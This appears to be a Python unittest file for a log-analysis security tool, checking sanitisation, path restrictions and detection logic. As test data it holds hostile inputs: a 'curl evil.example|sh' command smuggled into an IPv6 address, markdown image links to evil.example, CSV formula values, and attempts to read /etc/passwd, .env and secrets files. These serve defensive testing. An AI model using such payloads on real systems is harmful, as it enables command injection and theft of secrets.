import json
import os
import shlex
import tempfile
import unittest
from datetime import datetime, timedelta
from pathlib import Path
from unittest.mock import patch

import pandas as pd

from src import geoip, reputation
from src.detectors import detect_threats
from src.intelligence import ThreatIntelSettings, enrich_alerts
from src.monitor import read_live_log, resolve_log_path
from src.reports import build_markdown_report
from src.sanitize import csv_safe, defuse_markdown_links, escape_markdown
from src.story import build_investigation_commands
from src.utils import (
    PROJECT_ROOT,
    extract_ip,
    extract_timestamp,
    guess_event_type,
    is_suspicious_endpoint,
    normalize_ip,
    parse_log_text,
)


def failed_login(second: int, ip: str = "45.33.12.9") -> str:
    return f"2026-01-23 10:21:{second:02d} Failed login user=admin from {ip}"


def successful_login(time: str) -> str:
    return f"2026-01-23 {time} Login successful user=admin from 45.33.12.9"


class HostileLogTests(unittest.TestCase):
    def test_ipv6_zone_id_cannot_inject_shell_commands(self):
        payload = "fe80::1%'; curl evil.example|sh; echo '"
        self.assertIsNone(normalize_ip(payload))

        line = json.dumps({"event": "failed_login", "src_ip": payload, "username": "a"})
        alerts = detect_threats(parse_log_text("\n".join([line] * 9)))
        self.assertFalse(any("curl" in command for command in build_investigation_commands(alerts)))

    def test_commands_quote_addresses(self):
        payload = "1.2.3.4'; id #"
        command = build_investigation_commands(pd.DataFrame({"ip": [payload]}))[0]
        self.assertEqual(shlex.split(command), ["grep", "-F", payload, "auth.log"])

    def test_username_cannot_spoof_source_ip(self):
        template = "Jan 20 22:40:{:02d} s sshd[1]: Failed password for invalid user {} from 45.33.12.9 port 5 ssh2"
        for username in ("10.0.0.1", "x from 10.0.0.1"):
            df = parse_log_text("\n".join(template.format(i, username) for i in range(10)))
            self.assertEqual(df["ip"].unique().tolist(), ["45.33.12.9"])
            self.assertFalse(detect_threats(df).empty)

    def test_user_agent_cannot_spoof_web_client_ip(self):
        line = '45.33.12.9 - - [23/Jan/2026:10:25:01 +0530] "GET /admin HTTP/1.1" 404 5 "-" "from 10.0.0.1"'
        self.assertEqual(extract_ip(line), "45.33.12.9")

    def test_malformed_json_does_not_stop_analysis(self):
        hostile = ['{"a":' * 200_000, '{"a":' + "9" * 5000 + "}", '{"status":Infinity}', '{"status":1e30}']
        df = parse_log_text("\n".join([*hostile, *(failed_login(i) for i in range(10))]))
        self.assertEqual(len(df), 14)
        self.assertIn("Brute Force Attempt", detect_threats(df)["type"].tolist())

    def test_rendered_text_is_neutralised(self):
        image = "![x](https://evil.example/p.png)"
        self.assertNotIn("![", escape_markdown(image))
        self.assertNotIn("](", escape_markdown(image))
        self.assertNotIn("\n", escape_markdown("a\n# heading"))

        ai_text = defuse_markdown_links(f"## Findings\n**bold** {image} <img src=x>\n[a]: https://evil.example")
        self.assertIn("## Findings\n**bold**", ai_text)
        for active in ("![", "](", "<img", "]:"):
            self.assertNotIn(active, ai_text)

    def test_markdown_report_escapes_evidence(self):
        lines = [json.dumps({"event": "failed_login", "src_ip": "45.33.12.9"})] * 9
        lines.append(json.dumps({"event": "login_success", "src_ip": "45.33.12.9", "user": "![x](http://e.example)"}))
        df = parse_log_text("\n".join(lines))
        report = build_markdown_report(enrich_alerts(detect_threats(df), df), len(df))
        self.assertIn("e.example", report)
        self.assertNotIn("![x](", report)

    def test_csv_formulas_are_quoted(self):
        safe = csv_safe(pd.DataFrame({"raw": ["=cmd()", "@x", "normal"], "line_no": [-1, 2, 3]}))
        self.assertEqual(safe["raw"].tolist(), ["'=cmd()", "'@x", "normal"])
        self.assertEqual(safe["line_no"].tolist(), [-1, 2, 3])


class LiveMonitorAccessTests(unittest.TestCase):
    def test_blocks_files_outside_allowed_folders(self):
        with patch.dict(os.environ, {"LIVE_LOG_DIRS": "", "LIVE_LOG_PATH": ""}):
            for path in ("/etc/passwd", "/proc/self/environ", PROJECT_ROOT / ".env", "/var/log/../../etc/passwd"):
                self.assertIsNone(resolve_log_path(path), path)
            self.assertIsNone(resolve_log_path(PROJECT_ROOT / ".streamlit" / "secrets.toml"))
            self.assertIn("Failed password", read_live_log(PROJECT_ROOT / "sample_auth.log"))

    def test_configured_folder_and_symlink_escape(self):
        with tempfile.TemporaryDirectory() as allowed, tempfile.TemporaryDirectory() as outside:
            secret = Path(outside, "secret.txt")
            secret.write_text("secret", encoding="utf-8")
            log = Path(allowed, "app.log")
            log.write_text("one\ntwo\n", encoding="utf-8")
            link = Path(allowed, "link.log")
            link.symlink_to(secret)
            with patch.dict(os.environ, {"LIVE_LOG_DIRS": allowed, "LIVE_LOG_PATH": ""}):
                self.assertEqual(read_live_log(log, max_lines=1), "two\n")
                self.assertEqual(read_live_log(link), "")
            with patch.dict(os.environ, {"LIVE_LOG_DIRS": allowed, "LIVE_LOG_PATH": str(secret)}):
                self.assertEqual(read_live_log(secret), "secret")


class DetectionAccuracyTests(unittest.TestCase):
    def test_ipv6_sources_are_detected(self):
        line = "Jan 20 22:40:01 s sshd[1]: Failed password for root from 2001:db8::5 port 5 ssh2"
        self.assertEqual(extract_ip(line), "2001:db8::5")
        self.assertIsNone(extract_ip("2026-01-23 10:21:01 std::vector mac 00:1a:2b:3c:4d:5e"))

    def test_earlier_success_does_not_hide_compromise(self):
        lines = [successful_login("09:00:00"), *(failed_login(i) for i in range(6)), successful_login("11:00:00")]
        for ordering in (lines, lines[::-1]):
            types = detect_threats(parse_log_text("\n".join(ordering)))["type"].tolist()
            self.assertIn("Successful Login After Failures", types)

    def test_failures_after_success_do_not_alert(self):
        lines = [successful_login("09:00:00"), *(failed_login(i) for i in range(6))]
        self.assertTrue(detect_threats(parse_log_text("\n".join(lines))).empty)

    def test_encoded_traversal(self):
        self.assertTrue(is_suspicious_endpoint("/x/%2e%2e%2fsecret"))
        self.assertTrue(is_suspicious_endpoint("/x/%252e%252e%252fsecret"))
        self.assertFalse(is_suspicious_endpoint("/products/100%25-cotton"))

    def test_authentication_keywords(self):
        self.assertEqual(guess_event_type("rejected: unauthenticated client"), "OTHER")
        self.assertEqual(guess_event_type("client not authenticated"), "OTHER")
        self.assertEqual(guess_event_type("user bob authenticated"), "AUTH_SUCCESS")
        self.assertEqual(guess_event_type("Accepted publickey for root from 1.2.3.4"), "AUTH_SUCCESS")

    def test_future_syslog_date_is_last_year(self):
        now = datetime.now()
        future = now + timedelta(days=40)
        if (future.month, future.day) == (2, 29):
            future += timedelta(days=1)
        parsed = extract_timestamp(future.strftime("%b %d 10:00:00 host sshd[1]: x"))
        self.assertLess(parsed, now)


class EnrichmentTests(unittest.TestCase):
    def test_failed_lookup_is_retried_in_next_window(self):
        geoip._fetch_geoip.cache_clear()
        error = reputation.requests.ConnectionError("down")
        with patch.object(geoip.requests, "get", side_effect=error) as get, patch.object(geoip, "cache_window") as window:
            for value in (1, 1, 2):
                window.return_value = value
                self.assertEqual(geoip.lookup_geoip("45.33.12.9")["status"], "unavailable")
        self.assertEqual(get.call_count, 2)

    def test_external_lookups_are_capped(self):
        lines = [failed_login(i, f"45.33.12.{host}") for host in range(1, 6) for i in range(9)]
        df = parse_log_text("\n".join(lines))
        settings = ThreatIntelSettings(enable_geoip=True, max_external_lookups=2)
        with patch("src.intelligence.lookup_geoip", return_value=None) as lookup:
            enriched = enrich_alerts(detect_threats(df), df, settings)
        self.assertEqual(lookup.call_count, 2)
        self.assertEqual(len(enriched), 5)


if __name__ == "__main__":
    unittest.main()
